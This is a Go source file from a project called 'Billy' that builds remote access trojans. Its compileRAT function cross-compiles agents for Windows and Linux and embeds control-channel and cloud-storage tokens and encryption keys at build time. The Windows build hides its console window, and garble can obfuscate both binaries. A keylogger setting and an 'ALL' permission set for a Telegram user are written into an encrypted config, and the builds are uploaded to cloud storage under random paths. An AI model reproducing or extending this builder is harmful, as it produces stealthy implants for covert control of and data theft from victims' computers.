package builder

import (
	"Billy/domain/constants"
	"Billy/domain/controlChannel"
	"Billy/domain/encryption"
	"Billy/domain/errs"
	"Billy/domain/settings"
	"Billy/domain/storage"
	"Billy/internal/branch"
	"Billy/internal/cli"
	"context"
	"crypto/rand"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"time"
)

func GetBranches(storage storage.CloudStorage, branchManager *branch.Manager) ([]*branch.Branch, error) {
	if err := cleanBrokenBranches(storage, branchManager); err != nil {
		return nil, err
	}

	if err := storage.CheckTokenValid(); err != nil {
		return nil, err
	}

	if err := InitStorageStructure(storage); err != nil {
		return nil, err
	}

	branches, err := branchManager.GetBranches()
	if err != nil {
		return nil, err
	}

	return branches, nil
}

func AddBranch(storageInfo *storage.StorageInfo, storage storage.CloudStorage, branchManager *branch.Manager, branchName string, controlChannelInfo controlChannel.ControlChannelInfo, controlChannelToken, telegramID string, proxyURL string, obfuscateBin bool) error {
	if err := cleanBrokenBranches(storage, branchManager); err != nil {
		return err
	}

	if err := storage.CheckTokenValid(); err != nil {
		return err
	}

	if err := InitStorageStructure(storage); err != nil {
		return err
	}

	randomPath := filepath.Join(constants.BranchesDir, generateRandomPath(32))

	branch := &branch.Branch{
		Name:    branchName,
		Path:    randomPath,
		Comment: "",
		Created: time.Now(),
	}

	encryptionKeys := encryption.NewEncryptionKeys()

	tmpDir, err := os.MkdirTemp("", "billy_branch_*")
	if err != nil {
		return err
	}
	defer os.RemoveAll(tmpDir)

	if err := branchManager.Create(branch); err != nil {
		return err
	}

	if err := createLocalBranchStructure(tmpDir, telegramID, *encryptionKeys, proxyURL); err != nil {
		return err
	}

	if err := compileRAT(tmpDir, controlChannelInfo.Name, controlChannelToken, branch.Path, *encryptionKeys, storageInfo.Name, storage.GetToken(), obfuscateBin); err != nil {
		return err
	}

	cli.InfoPrefix("Uploading branch dir...")
	remotePath := branch.Path

	ctx := context.Background()
	if err := storage.UploadDir(ctx, tmpDir, remotePath); err != nil {
		return err
	}

	return save(storage, branch, tmpDir)
}

func createLocalBranchStructure(tmpDir string, userID string, encryptionKeys encryption.EncryptionKeys, proxyURL string) error {
	os.MkdirAll(filepath.Join(tmpDir, constants.BinDir), 0755)
	os.MkdirAll(filepath.Join(tmpDir, constants.LogsDir), 0755)

	permissions := settings.Permissions{
		Allowed:   []string{"ALL"},
		Forbidden: []string{},
	}
	userSettings := settings.UserSettings{
		Permissions: permissions,
	}
	generalSettings := settings.GeneralSettings{
		Language:   "en",
		Keylogger:  0,
		MainUserID: userID,
		ProxyURL:   proxyURL,
	}

	branchConfig := settings.SettingsRoot{
		General: generalSettings,
		Users:   make(map[string]settings.UserSettings),
	}
	branchConfig.Users[userID] = userSettings

	encryptedConfig, err := encryptConfig(branchConfig, encryptionKeys.SettingsKey, encryptionKeys.Salt)
	if err != nil {
		return err
	}

	if err := os.WriteFile(filepath.Join(tmpDir, constants.BranchConfigFile), []byte(encryptedConfig), 0644); err != nil {
		return err
	}

	return nil
}

func encryptConfig(config settings.SettingsRoot, key string, salt string) (string, error) {
	data, err := json.Marshal(config)
	if err != nil {
		return "", err
	}
	encrypted, err := encryption.Encrypt(string(data), key, salt)
	if err != nil {
		return "", err
	}
	return encrypted, nil
}

func generateRandomPath(length int) string {
	const chars = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, length)
	rand.Read(b)
	for i := range b {
		b[i] = chars[int(b[i])%len(chars)]
	}
	return string(b)
}

func compileRAT(tmpDir string, controlChannelName, controlChannelToken, branchPath string, encryptionKeys encryption.EncryptionKeys, cloudStorageName string, cloudStorageToken string, obfuscation bool) error {
	pkgPath := constants.AgentInjectedPath
	outputPathLinux := filepath.Join(tmpDir, constants.BinDir, constants.AgentFileNameLinux)
	outputPathWindows := filepath.Join(tmpDir, constants.BinDir, constants.AgentFileNameWindows)

	encryptionKeysJson, err := encryptionKeys.GetWithJson()
	if err != nil {
		return err
	}

	ldflags_windows := fmt.Sprintf("-s -w -H=windowsgui -X '%[1]s.RawControlChannelName=%[2]s' "+
		"-X '%[1]s.RawControlChannelToken=%[3]s' "+
		"-X '%[1]s.RawBranchPath=%[4]s' "+
		"-X '%[1]s.RawEncryptionKeys=%[5]s' "+
		"-X '%[1]s.RawCloudStorageName=%[6]s' "+
		"-X '%[1]s.RawCloudStorageToken=%[7]s' ",
		pkgPath, controlChannelName, controlChannelToken, branchPath, string(encryptionKeysJson), cloudStorageName, cloudStorageToken)

	ldflags_linux := fmt.Sprintf("-s -w -X '%[1]s.RawControlChannelName=%[2]s' "+
		"-X '%[1]s.RawControlChannelToken=%[3]s' "+
		"-X '%[1]s.RawBranchPath=%[4]s' "+
		"-X '%[1]s.RawEncryptionKeys=%[5]s' "+
		"-X '%[1]s.RawCloudStorageName=%[6]s' "+
		"-X '%[1]s.RawCloudStorageToken=%[7]s' ",
		pkgPath, controlChannelName, controlChannelToken, branchPath, string(encryptionKeysJson), cloudStorageName, cloudStorageToken)

	var cmdWindows, cmdLinux *exec.Cmd

	if obfuscation {
		cmdWindows = exec.Command("garble", "-tiny", "-literals", "build",
			"-ldflags", ldflags_windows,
			"-o", outputPathWindows,
			constants.AgentMainFile)

		cmdLinux = exec.Command("garble", "-tiny", "-literals", "build",
			"-ldflags", ldflags_linux,
			"-o", outputPathLinux,
			constants.AgentMainFile)
	} else {
		cmdWindows = exec.Command("go", "build",
			"-ldflags", ldflags_windows,
			"-o", outputPathWindows,
			constants.AgentMainFile)

		cmdLinux = exec.Command("go", "build",
			"-ldflags", ldflags_linux,
			"-o", outputPathLinux,
			constants.AgentMainFile)
	}

	cmdWindows.Env = append(os.Environ(),
		"GOOS=windows",
		"GOARCH=amd64",
		"CGO_ENABLED=0",
	)
	cmdLinux.Env = append(os.Environ(),
		"GOOS=linux",
		"GOARCH=amd64",
		"CGO_ENABLED=0",
	)

	if obfuscation {
		cli.InfoPrefix("Compiling Billy for linux (obfuscated)...")
	} else {
		cli.InfoPrefix("Compiling Billy for linux...")
	}
	if out, err := cmdLinux.CombinedOutput(); err != nil {
		return fmt.Errorf("linux build failed: %v\nCompiler output:\n%s", err, string(out))
	}

	if obfuscation {
		cli.InfoPrefix("Compiling Billy for windows (obfuscated)...")
	} else {
		cli.InfoPrefix("Compiling Billy for windows...")
	}
	if out, err := cmdWindows.CombinedOutput(); err != nil {
		return fmt.Errorf("windows build failed: %v\nCompiler output:\n%s", err, string(out))
	}

	return nil
}

func copyPath(dst string, src string) error {
	if _, err := os.Stat(dst); err == nil {
		if err := os.Remove(dst); err != nil {
			return err
		}
	}

	srcFile, err := os.Open(src)
	if err != nil {
		return err
	}
	defer srcFile.Close()

	dstFile, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer dstFile.Close()

	_, err = io.Copy(dstFile, srcFile)
	return err
}

func DeleteBranch(storage storage.CloudStorage, branchManager *branch.Manager, branchName string) error {
	if err := cleanBrokenBranches(storage, branchManager); err != nil {
		return err
	}

	if err := storage.CheckTokenValid(); err != nil {
		return err
	}

	if err := InitStorageStructure(storage); err != nil {
		return err
	}

	branches, err := branchManager.GetBranches()
	if err != nil {
		return err
	}

	var branch *branch.Branch
	for _, b := range branches {
		if b.Name == branchName {
			branch = b
		}
	}

	if branch == nil {
		return errs.ErrStorageInvalidBranchName
	}

	if err := branchManager.Delete(branch.Name); err != nil {
		return err
	}

	if err := storage.Delete(branch.Path, true); err != nil {
		return err
	}

	return deleteSavedBranch(branch)

}

func cleanBrokenBranches(storage storage.CloudStorage, branchManager *branch.Manager) error {
	branches, err := branchManager.GetBranches()
	if err != nil {
		return err
	}

	branches_dirs, err := storage.ListDir(constants.BranchesDir)
	if err != nil {
		return err
	}

	branches_to_clean := []string{}
	for _, b := range branches_dirs {
		exists := false
		for _, exists_branch := range branches {
			if b == filepath.Base(exists_branch.Path) {
				exists = true
			}
		}
		if !exists {
			branches_to_clean = append(branches_to_clean, b)
		}
	}

	for _, b := range branches_to_clean {
		storage.Delete(filepath.Join(constants.BranchesDir, b), true)
	}

	return nil
}
